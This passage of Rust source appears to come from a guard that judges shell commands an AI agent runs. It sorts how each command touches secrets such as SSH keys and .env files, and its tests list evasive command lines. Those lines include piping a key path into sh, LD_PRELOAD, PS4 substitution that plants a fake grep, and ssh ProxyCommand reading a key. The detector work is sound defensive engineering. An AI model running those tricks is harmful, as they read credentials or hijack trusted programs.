                }
            }
        }
    }
    for target in &command.writes {
        if holds(target, object) {
            found.push(Other);
        }
    }
    let reads_its_input = READ_PROGRAMS.contains(&name) || SEARCH_PROGRAMS.contains(&name);
    for source in &command.reads {
        if holds(source, object) {
            found.push(if reads_its_input && contained {
                Read
            } else {
                Other
            });
        }
    }
    if command
        .inputs
        .iter()
        .any(|input| input.to_ascii_lowercase().contains(object))
    {
        // A here-document or a here-string `cat` prints, in a line that
        // runs nothing, with nothing the shell expands in it.
        let shown = name == "cat"
            && contained
            && !runs
            && command
                .inputs
                .iter()
                .all(|input| !input.contains('$') && !input.contains('`'));
        found.push(if shown { Text } else { Other });
    }
}

/// The effect of each word after `program` (lowercase, no folder).
fn arg_effects(program: &str, args: &[Word]) -> Vec<Effect> {
    // `printf -v name` stores what it prints in a variable the line may
    // run (`printf -v c 'cat %s' key; $c`).
    let stores = program == "printf" && args.iter().any(|word| word.text.starts_with("-v"));
    if TEXT_PROGRAMS.contains(&program) && !stores {
        return vec![Text; args.len()];
    }
    if INSPECT_PROGRAMS.contains(&program) {
        return vec![Inspect; args.len()];
    }
    if READ_PROGRAMS.contains(&program) {
        // An option's own word is not placed: its value may name a file.
        return args
            .iter()
            .map(|word| {
                if word.text.starts_with('-') {
                    Other
                } else {
                    Read
                }
            })
            .collect();
    }
    match program {
        "grep" | "egrep" | "fgrep" => search_effects(args, &GREP),
        "rg" => search_effects(args, &RG),
        "git" if args.first().is_some_and(|word| word.text == "grep") => {
            let mut effects = vec![Text];
            effects.extend(search_effects(&args[1..], &GIT_GREP));
            effects
        }
        _ => vec![Other; args.len()],
    }
}

/// The effect of each word of a search: the pattern is text, a file of
/// patterns and every file searched are read. An option the table does
/// not know leaves every word `Other`: its value may be a file it reads
/// or a program it runs (`rg --pre`).
fn search_effects(args: &[Word], spec: &Search) -> Vec<Effect> {
    let unread = vec![Other; args.len()];
    let mut effects = vec![Other; args.len()];
    let mut operands = Vec::new();
    let mut pattern_given = false;
    let mut options_end = false;
    let mut value_next = false;
    for (at, word) in args.iter().enumerate() {
        let text = word.text.as_str();
        if value_next {
            value_next = false;
            continue;
        }
        if options_end || text == "-" || !text.starts_with('-') {
            operands.push(at);
            continue;
        }
        effects[at] = Text;
        if text == "--" {
            options_end = true;
            continue;
        }
        let (glued, effect, pattern) = match option_takes(text, spec) {
            Takes::Unknown => return unread,
            Takes::Nothing => continue,
            Takes::Value {
                glued,
                effect,
                pattern,
            } => (glued, effect, pattern),
        };
        let Some(slot) = effects.get_mut(if glued { at } else { at + 1 }) else {
            return unread;
        };
        *slot = effect;
        pattern_given |= pattern;
        value_next = !glued;
    }
    for (index, at) in operands.into_iter().enumerate() {
        effects[at] = if index == 0 && !pattern_given {
            Text
        } else {
            Read
        };
    }
    effects
}

/// The effect of each word after a search program (`grep`, `egrep`,
/// `fgrep`, `rg`): the pattern is text, what it searches is read, and an
/// option the table does not know leaves every word `Other`. `None` for
/// another program.
pub(super) fn search_word_effects(program: &str, args: &[Word]) -> Option<Vec<Effect>> {
    match program {
        "grep" | "egrep" | "fgrep" => Some(search_effects(args, &GREP)),
        "rg" => Some(search_effects(args, &RG)),
        _ => None,
    }
}

/// Whether `rg` is handed its patterns in a file (`-f FILE`, `--file`):
/// where one of them is no valid regex, rg prints every pattern it read
/// in the error (measured: `regex parse error: (?:API_KEY=abc(def)|...`),
/// whatever its other options, so the file is shown. GNU grep names only
/// the line number of a bad pattern.
pub(super) fn patterns_from_a_file(program: &str, args: &[Word]) -> bool {
    if program != "rg" {
        return false;
    }
    for word in args {
        let text = word.text.as_str();
        if text == "--" {
            break;
        }
        if text.starts_with("--file") {
            return true;
        }
        if let Some(letters) = text.strip_prefix('-').filter(|l| !l.starts_with('-')) {
            for letter in letters.chars() {
                if letter == 'f' {
                    return true;
                }
                if RG.valued.contains(letter) {
                    break;
                }
            }
        }
    }
    false
}

/// Whether a search prints only an answer about what it finds, read as
/// the program reads its options: an exit status (`-q`, `--quiet`,
/// `--silent`), a count (`-c`, `--count`) or the names of the files
/// (`-l`, `-L`, `--files-with-matches`, `--files-without-match`). For
/// `rg`, `-L` follows links and is no answer.
pub(super) fn search_prints_answer_only(program: &str, args: &[Word]) -> bool {
    let (spec, letters) = match program {
        "grep" | "egrep" | "fgrep" => (&GREP, "qclL"),
        "rg" => (&RG, "qcl"),
        _ => return false,
    };
    let mut answer = false;
    let mut value_next = false;
    for word in args {
        let text = word.text.as_str();
        if value_next {
            value_next = false;
            continue;
        }
        if text == "--" {
            break;
        }
        if text == "-" || !text.starts_with('-') {
            continue;
        }
        match text.strip_prefix("--") {
            Some(long) => {
                answer |= matches!(
                    long,
                    "quiet" | "silent" | "count" | "files-with-matches" | "files-without-match"
                );
            }
            None => {
                answer |= text[1..]
                    .chars()
                    .take_while(|letter| !spec.valued.contains(*letter))
                    .any(|letter| letters.contains(letter));
            }
        }
        value_next = matches!(option_takes(text, spec), Takes::Value { glued: false, .. });
    }
    answer
}

/// What an option word of a search takes.
#[derive(Debug, PartialEq, Eq)]
enum Takes {
    /// An option the table does not know.
    Unknown,
    /// No value.
    Nothing,
    /// A value, glued to the word or the next word; its effect, and
    /// whether it gives the pattern (so the first operand is a file).
    Value {
        glued: bool,
        effect: Effect,
        pattern: bool,
    },
}

fn option_takes(text: &str, spec: &Search) -> Takes {
    if let Some(long) = text.strip_prefix("--") {
        let (name, glued) = long
            .split_once('=')
            .map_or((long, false), |(name, _)| (name, true));
        return match name {
            "regexp" | "file" => Takes::Value {
                glued,
                effect: if name == "file" { Read } else { Text },
                pattern: true,
            },
            _ if glued && spec.long_text.contains(&name) => Takes::Nothing,
            _ if !glued && spec.long_flags.contains(&name) => Takes::Nothing,
            _ => Takes::Unknown,
        };
    }
    let letters = &text[1..];
    for (index, letter) in letters.char_indices() {
        if spec.valued.contains(letter) {
            return Takes::Value {
                glued: index + 1 < letters.len(),
                effect: if letter == 'f' { Read } else { Text },
                pattern: matches!(letter, 'e' | 'f'),
            };
        }
        if !spec.flags.contains(letter) {
            return Takes::Unknown;
        }
    }
    Takes::Nothing
}

/// The ssh client's words. A key (`-i`, `-o IdentityFile=`) signs and is
/// never shown: looked at. A line that hands the client a configuration
/// file (`-F`) is outside the grammar ([`understood`]).
/// A word of the client (an option, its value, the host) that the shell
/// expands or matches leaves every word `Other`: it may be several words,
/// or an option, and what the client gets is not shown. A setting of the
/// client's own (port, user, timeouts) and the host are text; the remote
/// command is a line of its own, read for what it does there. A setting that runs a command or loads a library here
/// (`ProxyCommand`, `-I`, `PKCS11Provider`), writes a file (`-E`,
/// `UserKnownHostsFile` other than `/dev/null`), forwards the agent (`-A`)
/// or a port (`-L`), or that the table does not know leaves every word of
/// the client `Other`, and so does a line whose output does not stay text.
fn ssh_places(args: &[Word], object: &str, contained: bool, depth: u8, found: &mut Vec<Effect>) {
    let unread = |found: &mut Vec<Effect>| {
        if args.iter().any(|word| holds(word, object)) {
            found.push(Other);
        }
    };
    if !contained {
        return unread(found);
    }
    let mut local = Vec::new();
    let mut skip = false;
    for (at, word) in args.iter().enumerate() {
        let text = word.text.as_str();
        if skip {
            skip = false;
            continue;
        }
        // A word of the client the shell expands or matches may be several
        // words, or an option: what the client gets is not shown.
        if !word.is_plain() {
            return unread(found);
        }
        if text.len() < 2 || !text.starts_with('-') || text == "--" {
            // The host, then the remote command.
            let host = if text == "--" { at + 1 } else { at };
            let mut words = args[host.min(args.len())..].iter();
            if let Some(host) = words.next() {
                if !host.is_plain() {
                    return unread(found);
                }
                if holds(host, object) {
                    local.push(placed(host, Text, contained));
                }
            }
            let remote: Vec<&str> = words.map(|w| w.text.as_str()).collect();
            let remote = remote.join(" ");
            if remote.to_ascii_lowercase().contains(object) {
                places_in(&remote, object, depth + 1, &mut local);
            }
            break;
        }
        // An option that runs, loads or writes something here, or that the
        // table does not know, leaves no word of the client placed.
        let Some((place, letter, value)) = ssh_option(&text[1..], at, args) else {
            return unread(found);
        };
        let effect = ssh_value_effect(letter, value);
        if effect == Other {
            return unread(found);
        }
        if holds(word, object) {
            local.push(placed(
                word,
                if place == at { effect } else { Text },
                contained,
            ));
        }
        if place > at {
            if !args[place].is_plain() {
                return unread(found);
            }
            if holds(&args[place], object) {
                local.push(placed(&args[place], effect, contained));
            }
            skip = true;
        }
    }
    found.extend(local);
}

/// An ssh option cluster at `args[at]`: where its value stands (`at`
/// itself when glued, or when the cluster takes none), its valued letter
/// (`' '` for none) and the value. `None` for a letter the table does not
/// know or a value missing.
fn ssh_option<'a>(letters: &'a str, at: usize, args: &'a [Word]) -> Option<(usize, char, &'a str)> {
    for (index, letter) in letters.char_indices() {
        if SSH_VALUED.contains(letter) {
            let glued = &letters[index + 1..];
            if !glued.is_empty() {
                return Some((at, letter, glued));
            }
            let value = args.get(at + 1)?;
            return Some((at + 1, letter, value.text.as_str()));
        }
        if !SSH_FLAGS.contains(letter) {
            return None;
        }
    }
    Some((at, ' ', ""))
}

/// The effect of the value of an ssh option.
fn ssh_value_effect(letter: char, value: &str) -> Effect {
    // A configuration file handed to the client (`-F`) could direct what it
    // does with the key: such a line is outside the grammar ([`understood`])
    // and never reaches here.
    let key = Inspect;
    match letter {
        'i' => key,
        'F' => Read,
        'o' => {
            let setting = value.to_ascii_lowercase();
            let name = setting
                .split(|c: char| c == '=' || c.is_whitespace())
                .next()
                .unwrap_or_default();
            // Host keys written nowhere: the only known-hosts file is
            // `/dev/null` (the first of several is the one written).
            let given =
                setting[name.len()..].trim_start_matches(|c: char| c == '=' || c.is_whitespace());
            let to_null = given == "/dev/null"
                && matches!(name, "userknownhostsfile" | "globalknownhostsfile");
            if SSH_KEY_SETTINGS.contains(&name) {
                key
            } else if SSH_TEXT_SETTINGS.contains(&name) || to_null {
                Text
            } else {
                Other
            }
        }
        'l' | 'p' | 'c' | 'm' | 'J' | 'b' | 'B' | 'e' | 'O' | 'Q' | 'W' | ' ' => Text,
        _ => Other,
    }
}

/// The objects of `family` that `line` names, when each stands only where
/// the family allows; `None` when one does not, or the line names none.
fn objects_let_go(line: &str, lower: &str, family: Family) -> Option<Vec<&'static str>> {
    let names: Vec<&'static str> = objects(family)
        .iter()
        .copied()
        .filter(|object| lower.contains(object))
        .collect();
    let every_place_allowed = names.iter().all(|name| {
        let places = places_of(line, name);
        !places.is_empty() && places.iter().all(|effect| allowed(family, *effect))
    });
    (!names.is_empty() && every_place_allowed).then_some(names)
}

/// `line` with every place of each name written `x`, matched whatever its
/// case.
fn masked(line: &str, names: &[&str]) -> String {
    names.iter().fold(line.to_string(), |text, name| {
        let lower = text.to_ascii_lowercase();
        let mut out = String::with_capacity(text.len());
        let mut last = 0;
        for (at, _) in lower.match_indices(name) {
            out.push_str(&text[last..at]);
            out.push('x');
            last = at + name.len();
        }
        out.push_str(&text[last..]);
        out
    })
}

/// The object a finding names in its detail: its first text in backquotes.
fn quoted_object(detail: &str) -> Option<&str> {
    let (_, rest) = detail.split_once('`')?;
    rest.split_once('`').map(|(object, _)| object)
}

/// The charged findings of `analysis` but those at `skip`, by name and
/// score, sorted. The floor for a part of the line the guard cannot read
/// (`shell_line_not_literal`) is left out: it is set again once the
/// findings let go are taken out.
fn charged_but(analysis: &CommandAnalysis, skip: &[usize]) -> Vec<(String, u32)> {
    let mut left: Vec<(String, u32)> = analysis
        .signals
        .iter()
        .enumerate()
        .filter(|(at, signal)| {
            signal.score > 0 && !skip.contains(at) && signal.signal != "shell_line_not_literal"
        })
        .map(|(_, signal)| (signal.signal.clone(), signal.score))
        .collect();
    left.sort_unstable();
    left
}

/// The findings of `analysis` the effect of `line` lets go, by their index
/// in its signals: each a secret or a tampering finding whose every object
/// the line names stands only where its family allows, and, all of them
/// together, the findings that judging the line again with those objects
/// written `x` no longer raises, while it raises every other finding as
/// before. `judge` judges a line as the guard does before this gate.
pub(crate) fn findings_let_go(
    line: &str,
    analysis: &CommandAnalysis,
    judge: impl Fn(&str) -> CommandAnalysis,
) -> Vec<usize> {
    let lower = line.to_ascii_lowercase();
    if line.len() > LONGEST_LINE {
        return Vec::new();
    }
    let mut let_go = Vec::new();
    let mut names: Vec<&str> = Vec::new();
    for (at, signal) in analysis.signals.iter().enumerate() {
        let Some(family) = family(&signal.signal).filter(|_| signal.score > 0) else {
            continue;
        };
        // A finding whose path the line does not write was read from where
        // the line runs (a path joined to its folder or its home): this
        // reading of the words does not place it. (Some findings quote what
        // the act is, not a path: that is no object.)
        if quoted_object(&signal.detail).is_some_and(|object| {
            object.contains('/') && !lower.contains(&object.to_ascii_lowercase())
        }) {
            continue;
        }
        if let Some(objects) = objects_let_go(line, &lower, family) {
            let_go.push(at);
            names.extend(objects);
        }
    }
    if let_go.is_empty() {
        return let_go;
    }
    let again = judge(&masked(line, &names));
    if charged_but(&again, &[]) != charged_but(analysis, &let_go) {
        return Vec::new();
    }
    let_go
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::mcp::AnalysisSignal;

    fn analysis(line: &str, signals: &[(&str, u32)]) -> CommandAnalysis {
        CommandAnalysis {
            command: line.into(),
            risk_score: signals.iter().map(|(_, score)| score).sum(),
            severity: "high".into(),
            signals: signals
                .iter()
                .map(|(signal, score)| AnalysisSignal {
                    signal: (*signal).into(),
                    score: *score,
                    detail: String::new(),
                })
                .collect(),
            recommendation: "deny".into(),
            explanation: String::new(),
            atr_matches: Vec::new(),
            asi_ids: Vec::new(),
        }
    }

    fn check(cases: &[(&str, &str, Vec<Effect>)]) {
        for (line, object, want) in cases {
            assert_eq!(&places_of(line, object), want, "{line:?} / {object:?}");
        }
    }

    #[test]
    fn a_word_is_placed_by_what_its_program_does_with_it() {
        check(&[
            ("echo ~/.ssh/id_rsa", ".ssh", vec![Text]),
            ("printf '%s' ~/.ssh/id_rsa", ".ssh", vec![Text]),
            (
                "printf -v c 'cat %s' ~/.ssh/id_rsa; $c",
                ".ssh",
                vec![Other],
            ),
            ("printf -vc 'cat %s' ~/.ssh/id_rsa", ".ssh", vec![Other]),
            ("echo -v ~/.ssh/id_rsa", ".ssh", vec![Text]),
            ("ls -la ~/.ssh/", ".ssh", vec![Inspect]),
            ("test -f ~/.ssh/id_ed25519", ".ssh", vec![Inspect]),
            ("cat ~/.ssh/id_rsa", ".ssh", vec![Read]),
            ("tail -20 /var/log/apt/history.log", "/var/log", vec![Read]),
            ("head --lines=5 /var/log/syslog", "/var/log", vec![Read]),
            ("wc --files0-from=/var/log/list", "/var/log", vec![Other]),
            ("./tool ~/.ssh/id_rsa", ".ssh", vec![Other]),
            ("python3 x.py ~/.ssh/id_rsa", ".ssh", vec![Other]),
            ("sudo -n ls /var/log/x", "/var/log", vec![Inspect]),
            ("timeout 5 cat /var/log/syslog", "/var/log", vec![Read]),
            ("TOKEN_DIR=x ls", "token", vec![Other]),
            ("git log token", "token", vec![Other]),
            ("echo x > ~/.ssh/authorized_keys", ".ssh", vec![Other]),
            (
                "cat ~/.ssh/id_rsa ~/.ssh/id_ed25519",
                ".ssh",
                vec![Read, Read],
            ),
        ]);
    }

    /// A program is read by its table only where it is the system's of
    /// its name and the line changes neither what a name runs nor how a
    /// program reads its options.
    #[test]
    fn only_the_systems_program_with_the_options_shown_is_read_by_its_table() {
        check(&[
            ("grep -n chpasswd r.txt", "chpasswd", vec![Text]),
            ("/usr/bin/grep -n chpasswd r.txt", "chpasswd", vec![Text]),
            ("/bin/cat /var/log/syslog", "/var/log", vec![Read]),
            ("rg --no-config -n chpasswd r.txt", "chpasswd", vec![Text]),
            ("./grep -n chpasswd r.txt", "chpasswd", vec![Other]),
            ("bin/rg -n chpasswd r.txt", "chpasswd", vec![Other]),
            ("~/bin/cat /var/log/syslog", "/var/log", vec![Other]),
            (
                "/usr/local/bin/grep -n chpasswd r.txt",
                "chpasswd",
                vec![Other],
            ),
            ("./sudo grep -n chpasswd r.txt", "chpasswd", vec![Other]),
            ("env -P . grep -n chpasswd r.txt", "chpasswd", vec![Other]),
            (
                "PATH=.:$PATH grep -n chpasswd r.txt",
                "chpasswd",
                vec![Other],
            ),
            (
                "LD_PRELOAD=./x.so cat /var/log/syslog",
                "/var/log",
                vec![Other],
            ),
            (
                "POSIXLY_CORRECT=1 grep chpasswd r.txt -n",
                "chpasswd",
                vec![Other],
            ),
            (
                "RIPGREP_CONFIG_PATH=./rc rg -n chpasswd r.txt",
                "chpasswd",
                vec![Other],
            ),
            (
                "export RIPGREP_CONFIG_PATH=./rc; rg -n chpasswd r.txt",
                "chpasswd",
                vec![Other],
            ),
            (
                "alias grep=./g; grep -n chpasswd r.txt",
                "chpasswd",
                vec![Other],
            ),
            (
                "hash -p ./g grep; grep -n chpasswd r.txt",
                "chpasswd",
                vec![Other],
            ),
            ("eval x; grep -n chpasswd r.txt", "chpasswd", vec![Other]),
            (
                "read -r \"$v\"; grep -n chpasswd r.txt",
                "chpasswd",
                vec![Other],
            ),
            (
                "(( ${v}=0 )); grep -n chpasswd r.txt",
                "chpasswd",
                vec![Other],
            ),
            (
                "a[${v}=0]=1; grep -n chpasswd r.txt",
                "chpasswd",
                vec![Other],
            ),
            // A program put on the search path under a name the line runs,
            // or under names it does not show.
            (
                "cp ./x /usr/local/bin/grep; grep -n chpasswd r.txt",
                "chpasswd",
                vec![Other],
            ),
            (
                "printf x > ~/.local/bin/rg; rg -n chpasswd r.txt",
                "chpasswd",
                vec![Other],
            ),
            (
                "tar -xf t.tar -C ~/.local/bin; grep -n chpasswd r.txt",
                "chpasswd",
                vec![Other],
            ),
            (
                "git clone h1/r ~/bin; grep -n chpasswd r.txt",
                "chpasswd",
                vec![Other],
            ),
            ("git grep -n chpasswd", "chpasswd", vec![Text]),
            (
                "git -C repo log -p; grep -n chpasswd r.txt",
                "chpasswd",
                vec![Text],
            ),
            // A trace prefix runs before the command it traces.
            (
                "PS4='$(cp ./x ~/.local/bin/grep)'; set -x; grep -n chpasswd r.txt",
                "chpasswd",
                vec![Other],
            ),
            ("set -x; grep -n chpasswd r.txt", "chpasswd", vec![Text]),
            // A value expanded as a prompt runs the substitutions it holds.
            (
                "x='$(cp ./x ~/.local/bin/grep)'; echo \"${x@P}\"; grep -n chpasswd r.txt",
                "chpasswd",
                vec![Other],
            ),
        ]);
    }

    /// The grammar both readers understand whole: anything outside it keeps
    /// every finding.
    #[test]
    fn only_the_small_grammar_is_understood() {
        for line in [
            "grep -q '^K=a' .env",
            "grep -q '^K=' .env || echo 'K=1' >> .env",
            "set -euo pipefail; cd /srv/app && wc -l .env",
            "set -x; grep -c = .env",
            "E=/srv/app/.env; grep -q K $E || printf 'K=1' >> \"${E}\"",
            "cat > .env <<'EOF'\nA=1\nEOF",
            "if [ -f .env ]; then grep -q K .env; fi",
            "{ echo A=1; echo B=2; } > .env",
            "grep -n token src | head -5 2>&1",
            "sudo grep -c K .env",
            "env grep -c K .env",
            "git grep -n chpasswd",
            "ssh h1 'grep -c K /srv/.env'",
            "grep -l KEY .env apps/*/.env",
            "bash -s <<'EOF'\ngrep -c = .env\nEOF",
            "ssh h1 'bash -s' <<'EOF'\ngrep -c = .env\nEOF",
        ] {
            assert!(understood(line), "{line:?}");
        }
        for line in [
            // Substitutions, arithmetic, quoting that builds text.
            "x=$(cat f); grep -q K .env",
            "x=`cat f`; grep -q K .env",
            "diff <(grep K .env) f",
            "echo $((1+1)); grep -q K .env",
            "(( n=1 )); grep -q K .env",
            "echo $[1]; grep -q K .env",
            "x=$'a'; grep -q K .env",
            "x=$\"a\"; grep -q K .env",
            "wc -l <<< \"$x\"",
            // Operators and names the grammar does not read.
            "echo \"${x@P}\"; grep -q K .env",
            "echo \"${!y}\"; grep -q K .env",
            "echo \"${x:-a}\"; grep -q K .env",
            "echo \"${x//a/b}\"; grep -q K .env",
            "echo $1; grep -q K .env",
            "echo $?; grep -q K .env",
            "echo $_; grep -q K .env",
            "grep -q K $HOME/.env",
            "grep -q K $E; E=.env",
            "E=a; E=b; grep -q K $E",
            "E='a b'; grep -q K $E",
            "E=-f.env; rg -c $E /dev/null",
            "a=(x y); grep -q K .env",
            // Variables the shell reads by itself.
            "PS4=x; set -x; grep -q K .env",
            "IFS=:; grep -q K .env",
            "PROMPT_COMMAND=x; grep -q K .env",
            "GREP_OPTIONS=-v grep -q K .env",
            "LD_PRELOAD=x grep -q K .env",
            "BASH_XTRACEFD=3; set -x; grep -q K .env",
            "GLOBIGNORE=x; grep -q K .env",
            // Settings that change what a word is.
            "set -f; grep -q K .env",
            "set -k; grep -q K .env PATH=.",
            "set -a; grep -q K .env",
            "set -- a; grep -q K .env",
            "shopt -s extglob; grep -q K .env",
            // Separators and compounds outside the grammar.
            "grep -q K .env &",
            "grep -c K .env |& cat",
            "( grep -q K .env )",
            "for f in a; do grep -q K .env; done",
            "while true; do grep -q K .env; done",
            "case x in x) grep -q K .env;; esac",
            "f() { grep -q K .env; }; f",
            "coproc grep -q K .env",
            "exec 3>&1; grep -q K .env",
            "eval x; grep -q K .env",
            "trap x EXIT; grep -q K .env",
            // Programs outside the table, or not the system's.
            "python3 x.py; grep -q K .env",
            "./grep -q K .env",
            "env -i grep -q K .env",
            "git log; git checkout x; grep -q K .env",
            "printf -v x y; grep -q K .env",
            "bash -c 'grep -q K .env'",
            "bash -s <<'EOF'\npython3 x\nEOF",
            "ssh h1 'bash -s' <<'EOF'\necho \"$(id)\"; grep -c = .env\nEOF",
            "ssh h1 <<'EOF'\npython3 x\nEOF",
            "xargs grep -q K < f",
            // A word the shell matches against the folder first.
            "grep -c K *",
            "rg -c K ?.env",
        ] {
            assert!(!understood(line), "{line:?}");
        }
    }

    /// rg echoes the patterns of a file in its regex error; grep does not.
    #[test]
    fn rg_shows_a_patterns_file() {
        let args = |line: &str| read_line(line).commands[0].words[1..].to_vec();
        for line in [
            "rg -f .env x",
            "rg -cf .env x",
            "rg --file=.env x",
            "rg --file .env x",
            "rg -c -f.env x",
        ] {
            assert!(patterns_from_a_file("rg", &args(line)), "{line}");
        }
        for line in [
            "rg -c x .env",
            "rg -- -f .env",
            "rg -A1 x f",
            "rg -e x .env",
        ] {
            assert!(!patterns_from_a_file("rg", &args(line)), "{line}");
        }
        assert!(!patterns_from_a_file("grep", &args("grep -f .env x")));
    }

    #[test]
    fn a_search_pattern_is_text_and_what_it_searches_is_read() {
        check(&[
            ("grep -n chpasswd reports/run1.txt", "chpasswd", vec![Text]),
            ("grep chpasswd /var/log/auth.log", "/var/log", vec![Read]),
            ("egrep -c 'usermod|useradd' r.txt", "usermod", vec![Text]),
            ("fgrep -l token src", "token", vec![Text]),
            ("grep -e x ~/.ssh/id_rsa", ".ssh", vec![Read]),
            ("grep -ex ~/.ssh/id_rsa", ".ssh", vec![Read]),
            ("grep -e token f", "token", vec![Text]),
            ("grep -etoken f", "token", vec![Text]),
            ("grep -f ~/.ssh/id_rsa f", ".ssh", vec![Read]),
            ("grep -f/home/u/.ssh/k f", ".ssh", vec![Read]),
            ("grep --regexp=token f", "token", vec![Text]),
            ("grep --regexp token f", "token", vec![Text]),
            ("grep --regexp x token.txt", "token", vec![Read]),
            ("grep --regexp=x token.txt", "token", vec![Read]),
            ("grep --file=~/.ssh/k f", ".ssh", vec![Read]),
            ("grep --file ~/.ssh/k f", ".ssh", vec![Read]),
            ("grep -A 3 token f", "token", vec![Text]),
            ("grep -A3 x token.txt", "token", vec![Read]),
            ("grep -A 3 x token.txt", "token", vec![Read]),
            ("grep -C 2 -rn token .", "token", vec![Text]),
            ("grep --include=*.env -rn x .", ".env", vec![Text]),
            ("grep --color token f", "token", vec![Text]),
            ("grep --color=never token f", "token", vec![Text]),
            ("grep -- -x ~/.ssh/k", ".ssh", vec![Read]),
            ("grep - token.txt", "token", vec![Read]),
            ("grep --exclude-from=~/.ssh/k x .", ".ssh", vec![Other]),
            ("grep --frobnicate token f", "token", vec![Other]),
            ("grep --include token f", "token", vec![Other]),
            ("grep --count=3 token f", "token", vec![Other]),
            ("grep -Q token f", "token", vec![Other]),
            ("grep token -e", "token", vec![Other]),
            ("rg --pre cat token f", "token", vec![Other]),
            ("rg -g '*.env' x .", ".env", vec![Text]),
            ("rg -n -t rust token src", "token", vec![Text]),
            ("rg -r x token f", "token", vec![Text]),
            (
                "git grep -n -l license.key HEAD -- scripts/",
                ".key",
                vec![Text],
            ),
            ("git grep x HEAD -- /var/log", "/var/log", vec![Read]),
            ("git grep -O token", "token", vec![Other]),
            ("git grep --open-files-in-pager token", "token", vec![Other]),
        ]);
    }

    #[test]
    fn a_word_the_shell_changes_or_assigns_is_not_placed() {
        check(&[
            ("echo $TOKEN", "token", vec![Other]),
            ("echo \"a${TOKEN}\"", "token", vec![Other, Other]),
            ("echo '$token'", "token", vec![Other]),
            ("echo `token`", "token", vec![Other, Other]),
            ("PAGER=token git log", "token", vec![Other]),
            ("echo \"token", "token", vec![Other]),
            ("echo $(cat ~/.ssh/k)", ".ssh", vec![Other, Other]),
            ("a=(cat ~/.ssh/k)", ".ssh", vec![Other, Other]),
        ]);
    }

    #[test]
    fn printed_text_stays_text_only_where_it_stays_on_this_host() {
        check(&[
            ("echo ~/.ssh/k | grep x | head", ".ssh", vec![Text]),
            ("echo ~/.ssh/k | sh", ".ssh", vec![Other]),
            ("echo ~/.ssh/k | xargs cat", ".ssh", vec![Other]),
            ("echo x | xargs cat ~/.ssh/k", ".ssh", vec![Other]),
            ("( echo ~/.ssh/k ) | sh", ".ssh", vec![Other]),
            ("{ echo ~/.ssh/k; } |& sh", ".ssh", vec![Other]),
            (
                "for i in 1; do echo ~/.ssh/k; done | sh",
                ".ssh",
                vec![Other],
            ),
            ("(echo a) || echo ~/.ssh/k", ".ssh", vec![Other]),
            ("echo ~/.ssh/k || true", ".ssh", vec![Text]),
            ("f() { echo ~/.ssh/k; }; f", ".ssh", vec![Other]),
            ("function f { echo ~/.ssh/k; }", ".ssh", vec![Other]),
            ("echo ~/.ssh/k > notes.md", ".ssh", vec![Text]),
            ("echo ~/.ssh/k > /dev/null", ".ssh", vec![Text]),
            (
                "echo ~/.ssh/k 2>/dev/stderr >/dev/stdout",
                ".ssh",
                vec![Text],
            ),
            ("echo ~/.ssh/k > run.sh", ".ssh", vec![Other]),
            ("echo ~/.ssh/k > out", ".ssh", vec![Other]),
            (
                "echo ~/.ssh/k > notes.md; cat notes.md",
                ".ssh",
                vec![Other],
            ),
            (
                "echo ~/.ssh/k > notes.md; wc < notes.md",
                ".ssh",
                vec![Other],
            ),
            (
                "echo ~/.ssh/k > notes.md; echo > notes.md",
                ".ssh",
                vec![Other],
            ),
            ("echo ~/.ssh/k > CLAUDE.md", ".ssh", vec![Other]),
            ("echo ~/.ssh/k > .claude/commands/x.md", ".ssh", vec![Other]),
            ("echo ~/.ssh/k > \"$F.md\"", ".ssh", vec![Other]),
            ("echo ~/.ssh/k > dir/", ".ssh", vec![Other]),
            ("echo ~/.ssh/k |", ".ssh", vec![Other]),
        ]);
    }

    #[test]
    fn a_file_read_on_the_input_is_read_only_by_a_reader() {
        check(&[
            ("wc -l < /var/log/syslog", "/var/log", vec![Read]),
            ("grep x < ~/.ssh/k", ".ssh", vec![Read]),
            ("sh < /var/log/syslog", "/var/log", vec![Other]),
            ("wc -l < /var/log/syslog | sh", "/var/log", vec![Other]),
        ]);
    }

    #[test]
    fn a_here_document_is_text_only_where_cat_shows_it_and_nothing_runs() {
        check(&[
            ("cat <<'EOF'\n~/.ssh/k\nEOF", ".ssh", vec![Text]),
            ("cat > notes.md <<'EOF'\n~/.ssh/k\nEOF", ".ssh", vec![Text]),
            ("cat <<'EOF'\n~/.ssh/k\nEOF\nbash x", ".ssh", vec![Other]),
            ("cat <<'EOF'\n~/.ssh/k\nEOF\n./x", ".ssh", vec![Other]),
            ("cat <<'EOF'\n~/.ssh/k\nEOF\n$X", ".ssh", vec![Other]),
            (
                "cat <<'EOF'\n~/.ssh/k\nEOF\necho $(date)",
                ".ssh",
                vec![Other],
            ),
            ("cat <<'EOF'\n~/.ssh/k\nEOF\nA=1", ".ssh", vec![Other]),
            ("cat <<EOF\n$HOME/.ssh/k\nEOF", ".ssh", vec![Other]),
            ("cat <<'EOF'\n`x` ~/.ssh/k\nEOF", ".ssh", vec![Other]),
            ("tee notes.md <<'EOF'\n~/.ssh/k\nEOF", ".ssh", vec![Other]),
            ("cat <<'EOF' | sh\n~/.ssh/k\nEOF", ".ssh", vec![Other]),
        ]);
    }

    #[test]
    fn the_ssh_client_uses_its_key_and_runs_the_remote_line_there() {
        check(&[
            ("ssh -i ~/.ssh/id_ed25519 h1 ls", ".ssh", vec![Inspect]),
            ("ssh -i~/.ssh/id_ed25519 h1", ".ssh", vec![Inspect]),
            ("ssh -vi ~/.ssh/k h1", ".ssh", vec![Inspect]),
            ("ssh -F cfg -i ~/.ssh/k h1", ".ssh", vec![Other]),
            ("ssh -F ~/.ssh/config h1", ".ssh", vec![Other]),
            ("ssh -o Include=x -i ~/.ssh/k h1", ".ssh", vec![Other]),
            ("ssh -o IdentityFile=~/.ssh/k h1", ".ssh", vec![Inspect]),
            ("ssh -oIdentityFile=~/.ssh/k h1", ".ssh", vec![Inspect]),
            ("ssh -o 'ProxyCommand cat ~/.ssh/k' h1", ".ssh", vec![Other]),
            ("ssh -oProxyCommand=~/.ssh/x h1", ".ssh", vec![Other]),
            (
                "ssh -o ConnectTimeout=10 h1 'grep -n chpasswd r.txt'",
                "chpasswd",
                vec![Text],
            ),
            ("ssh -o ConnectTimeout=token h1", "token", vec![Text]),
            ("ssh h1 'cat /var/log/syslog'", "/var/log", vec![Read]),
            ("ssh h1 'cat ~/.ssh/k'", ".ssh", vec![Read]),
            ("ssh -l token h1", "token", vec![Text]),
            ("ssh -v h1 token", "token", vec![Other]),
            ("ssh -E ~/.ssh/log h1", ".ssh", vec![Other]),
            (
